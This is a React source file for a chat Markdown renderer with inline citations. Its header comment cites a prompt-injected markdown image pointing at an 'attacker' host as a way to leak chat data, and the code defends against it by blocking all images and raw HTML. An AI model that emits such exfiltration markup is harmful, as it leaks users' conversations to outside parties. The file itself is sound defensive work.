"use client";

import { cn } from "@fuutu/ui";
import { code } from "@streamdown/code";
import { type ComponentProps, type ReactNode, useMemo } from "react";
import {
	defaultComponents,
	defaultRehypePlugins,
	Streamdown,
} from "streamdown";
import {
	citationNumber,
	InlineCitation,
	type InlineCitationSource,
	linkCitations,
} from "./inline-citation";

/*
 * Streamdown + Shiki; heavy, so only loaded lazily via `LazyMarkdown`.
 * Model output is untrusted: an injected `![](https://attacker/?d=…)` would
 * leak chat data on render. So no raw HTML, `harden` blocks every image, and
 * the `img` component renders only the URL as text.
 */

type Pluggable = NonNullable<
	ComponentProps<typeof Streamdown>["rehypePlugins"]
>[number];

const [harden] = defaultRehypePlugins.harden as unknown as [Pluggable, object];

const rehypePlugins: Pluggable[] = [
	defaultRehypePlugins.sanitize as Pluggable,
	defaultRehypePlugins.undoubleClobberPrefix as Pluggable,
	[
		harden,
		{
			allowedImagePrefixes: [],
			allowDataImages: false,
			allowedLinkPrefixes: ["*"],
			allowedProtocols: ["*"],
			defaultOrigin: undefined,
		},
	] as unknown as Pluggable,
];

function BlockedImage({ src, alt }: ComponentProps<"img">) {
	return (
		<span className="break-all text-muted-foreground text-xs">
			[{alt || "image"}: {typeof src === "string" ? src : ""}]
		</span>
	);
}

const plugins = { code };
const components = { img: BlockedImage };

const DefaultLink = defaultComponents.a as (
	props: ComponentProps<"a">,
) => ReactNode;

function citationComponents(citations: InlineCitationSource[]) {
	return {
		...components,
		a: (props: ComponentProps<"a">) => {
			const n = citationNumber(props.href);
			const source = n ? citations[n - 1] : undefined;
			return n && source ? (
				<InlineCitation index={n} source={source} />
			) : (
				<DefaultLink {...props} />
			);
		},
	};
}

export type ChatMarkdownProps = ComponentProps<typeof Streamdown> & {
	citations?: InlineCitationSource[];
};

export default function ChatMarkdown({
	className,
	citations,
	children,
	...props
}: ChatMarkdownProps) {
	const withCitations = useMemo(
		() => (citations?.length ? citationComponents(citations) : components),
		[citations],
	);
	const markdown =
		typeof children === "string" && citations?.length
			? linkCitations(children, citations.length)
			: children;
	return (
		<Streamdown
			{...props}
			className={cn(
				"size-full [&>*:first-child]:mt-0 [&>*:last-child]:mb-0",
				className,
			)}
			// Last, so no caller can switch the image and HTML rules off.
			components={withCitations}
			plugins={plugins}
			rehypePlugins={rehypePlugins}
		>
			{markdown}
		</Streamdown>
	);
}
